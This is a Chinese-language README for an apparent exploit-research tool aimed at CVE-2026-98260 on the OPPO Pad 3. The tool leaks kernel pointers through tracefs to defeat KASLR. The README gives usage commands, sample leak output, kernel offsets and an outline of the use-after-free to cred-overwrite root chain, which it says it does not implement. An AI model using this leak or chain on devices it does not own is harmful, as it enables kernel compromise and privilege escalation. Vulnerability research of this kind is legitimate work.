# CVE-2026-98260 · OPPO Pad 3（OPD2405）研究工具

![proof](proof/proof.png)

*上图：目标设备上到达的最终状态参考——ReSukiSU 显示 **LKM · 越狱模式**，SELinux 仍为「强制执行」。
这是**此前用上游二进制**跑出来的结果，用来标定"目标长什么样"；本仓库当前实现的是其中的侦察/泄漏环节，见「状态」表。*

面向 **OPPO Pad 3（OPD2405 / OP6159L1，Android 16，KMI `6.1.157-android14-11`）** 的独立实现，
只做两件可验证的事：**枚举 kmem trace 事件**、**通过 tracefs 泄漏内核指针并推算 KASLR / direct-map 基址**。

---

## 已验证环境

| 项目 | 值 |
|---|---|
| 设备 | OPPO Pad 3（`OPD2405` / `OP6159L1`） |
| 系统 | ColorOS / Android 16（SDK 36） |
| 内核 | `6.1.157-android14-11-o-*`（GKI，aarch64，page 4096） |
| 起始身份 | `adb shell`，`uid=2000`，`u:r:shell:s0`，`groups` 含 `readtracefs(3012)` |
| slab | `cred_jar=192` `task_struct=4800` `posix_timers_cache=264` |
| `/proc/slabinfo` | `-r--r----- root log`（shell 在 `log` 组 → 可读） |
| tracefs | `rw,seclabel,relatime,gid=3012` |
| 可写文件 | `tracing_on`、`trace_marker`、`buffer_size_kb`、`events/kmem/rss_stat/trigger` |
| 可读不可写 | `events/kmem/*/enable`（`-rw-r----- root readtracefs`） |
| 可读 | `per_cpu/*/trace_pipe_raw`（`-r--r----- root readtracefs`） |
| 其它 | `/sys/kernel/btf/vmlinux` 存在；`kptr_restrict` 置 0 后 `/proc/kallsyms` 可读 |

同一 KMI 下这些数字可以跨机型复用（低 21 位锚点一致），但换内核字符串就要重新核对。

---

## 状态

| 能力 | 命令 | 结果 | 说明 |
|---|---|---|---|
| 环境/能力自检 | `timer probe` | ✅ 已实测 | kernel、uid、SELinux、slab、tracefs、btf、kallsyms |
| 事件枚举 | `timer ids` | ✅ 已实测 | `rss_stat=273`、`mm_page_alloc=265`、`mm_page_free=263`，并打印字段布局 |
| 内核指针泄漏 | `timer leak [sec]` | ✅ 已实测 | 读 `trace_pipe_raw`，扫出内核指针并给出基址候选 |
| cred 写入 / 提权 | — | ❌ 未实现 | 见文末「未实现的部分」 |
| KernelSU late-load | — | ❌ 未实现 | 同上 |

实测输出：

```
$ timer probe
  kernel         Linux version 6.1.157-android14-11-o-g80a775ace889 ...
  identity       uid=2000
  selinux        u:r:shell:s0
  slab           cred_jar=192 task_struct=4800 posix_timers_cache=264
  slab match     yes (192/4800/264)
  tracefs        /sys/kernel/tracing
  writable       all four files
  btf            present
  kallsyms       readable
  trace buffer   16387 KB

$ timer leak 6
  tokens=4935 unique=4096
  base candidate 0xffffffd91e400000  (4935 hits / 4096 unique)
  ptr[0] 0xffffffd922ea4370 x1449
  ptr[1] 0xffffff8004f278c0 x1449
  ptr[2] 0xffffffd91e4c04c8 x167
```

---

## 原理

CVE-2026-98260 属于 **POSIX CPU timer 与 `de_thread()` 的生命周期错配**（上游修复：
`exec: Cleanup POSIX timers right after de_thread()`）。公开分析里的利用链大致是：

1. 在 `exec` 前后制造 POSIX CPU timer 的释放/复用窗口，让 `posix_timers_cache` 里的对象
   在仍被引用时被回收；
2. 用 tracefs（`kmem` 事件 + `rss_stat` 触发器）作为**观测与写入**的辅助手段：
   既能从原始记录里读出真实内核指针，也能借触发器在特定时机产生一次受控写入；
3. 由泄漏出的 `task_struct` / `cred` 地址算出目标字段（`cred+0x4` 起是 `uid/gid/suid/...`，
   本机 BTF 实测 `cred.uid=+0x4`、`task_struct.cred=+0x838`），把 cred 清零后让子进程
   以 `uid=0` 进入 `setuid(0)` / `execve(sh)`；
4. 需要常驻 root 时再走 KernelSU 的 LKM late-load。

**本仓库只实现第 2 步的"读"这一半**，并且是独立写的：

- 事件 `enable` 文件是 `root:readtracefs 0640`，shell 写不了 → 改用可写的
  `events/kmem/rss_stat/trigger` 及其 `enable_event:` 语法间接启用；
- 文本形式的 `/sys/kernel/tracing/trace` 里指针被**哈希**（`ptr=000000003e02cbb0`），拿不到地址
  → 必须读 `per_cpu/cpuN/trace_pipe_raw`；
- 原始记录头是 `type_len:5 | time_delta:27`，字段偏移随事件变化。对"泄漏"来说不必解帧：
  内核指针是唯一落在 `0xffff000000000000..0xffffffffffffffff` 且 8 字节对齐的值，
  按 4 字节步长扫描即可；扫出的地址按 `addr & ~0x1fffff` 聚类，命中最多的一簇就是本次开机基址候选。

字段布局可以用 `timer ids` 直接看（它解析 `events/kmem/<ev>/format`）：

```
  mm_page_alloc          id=265
    unsigned short common_type
    unsigned char  common_flags
    unsigned char  common_preempt_count
    int            common_pid
    unsigned long  pfn
    unsigned int   order
    unsigned long  gfp_flags
    int            migratetype
```

另外，`kmem_cache_alloc` 的 `call_site` 顺带印证了 slab 数字：

```
call_site=copy_process+0x160/0x21c4   bytes_req=4800  bytes_alloc=4800   ← task_struct
call_site=prepare_creds+0x20/0x254    bytes_req=176   bytes_alloc=192    ← cred
```

---

## 使用

### 主机侧（推荐）

```bash
python cve98260.py --list              # 看设备
python cve98260.py probe               # 环境自检
python cve98260.py ids                 # 事件 id + 字段布局
python cve98260.py leak --seconds 8    # 泄漏并推算基址
```

多设备时会弹出方向键选择器（`↑/↓` 或 `k/j` 移动，`Enter` 确认，`q` 退出）；
非 TTY 环境自动退化为编号选择；同一设备被多个 adb 二进制枚举到时自动去重。

| 参数 | 说明 |
|---|---|
| `--serial S` | 指定设备（USB 序列号或 `host:port`） |
| `--adb PATH` | 指定 adb |
| `--timer` / `--script` | 覆盖默认路径（默认与本脚本同目录） |
| `--dry-run` | 只做 preflight |
| `--timeout N` | 客户端超时（默认 1800s） |

### 设备侧

```sh
adb push timer /data/local/tmp/timer
adb push cve98260.sh /data/local/tmp/cve98260.sh
adb shell chmod 755 /data/local/tmp/timer /data/local/tmp/cve98260.sh

adb shell sh /data/local/tmp/cve98260.sh probe
adb shell sh /data/local/tmp/cve98260.sh ids
adb shell sh /data/local/tmp/cve98260.sh leak 8
```

`cve98260.sh` 在设备上执行，没有 adb 设备可选；它的 `-s/--serial` 仅写进 banner，便于和主机日志对账。

### 构建

```powershell
$cc = "E:\AndroidSdk\ndk\28.2.13676358\toolchains\llvm\prebuilt\windows-x86_64\bin\aarch64-linux-android35-clang.cmd"
& $cc -O2 -std=gnu11 -static -fno-pie -no-pie `
      -Wl,--gc-sections -Wl,-s -o timer timer.c
```

---

## 致谢与参考

本仓库的 C 代码、shell 脚本、Python 编排器均为**本仓库作者独立编写**，没有搬运他人仓库的源码。
在**技术路线**与**本机常量核对**上参考了下面这些公开工作，特此致谢：

| 来源 | 参考了什么 |
|---|---|
| [`zjns/CVE-2026-98260`](https://github.com/zjns/CVE-2026-98260)（Kofua） | 该 CVE 的原始公开分析与利用思路 |
| [`cuteaplane/CVE-2026-98260-for-OPD2501`](https://github.com/cuteaplane/CVE-2026-98260-for-OPD2501) | 同 KMI 移植的**思路**：用低 21 位锚点做自检、`tracefs` 作为观测/写原语；本仓库只借鉴方法，未包含其代码 |
| 上游修复提交 `acb03d3881818581052924a9bbbe92b8741ed448` | 漏洞成因：`exec: Cleanup POSIX timers right after de_thread()` |
| AOSP `ftrace` / `tracefs` 文档 | `enable_event:` 触发器语义、`trace_pipe_raw` 记录格式 |

如果你在自己的机型上复用这里的代码（低 21 位锚点、slab 尺寸、BTF 字段偏移），
请在 README 里注明来源并重新核对全部常量。

---

## 未实现的部分（说清楚，不假装）

- **cred 写入 / 提权**：没有实现。需要 POSIX CPU timer 的 UAF 原语、slab 造型、
  以及针对本机 `do_timer_create` / `copy_process` 指令点的低 21 位锚点校验；
  仓库里不提供这一段，也没有"看起来能跑"的替代品。
- **KernelSU late-load**：没有实现。
- 因此 `proof/proof.png` 记录的是**目标状态**（上游二进制在本机跑出的 LKM 越狱模式），
  不是本仓库当前代码的产物。

---

## 风险

- `leak` 会打开 kmem trace 事件并写 16 MB ring buffer，对性能有空载影响；结束时已把事件与 `tracing_on` 关掉。
- 本仓库代码不写内核内存，正常不会 panic；但 tracefs 属于调试设施，仍建议只在自有设备上使用。
- 不要在第三方设备上使用。
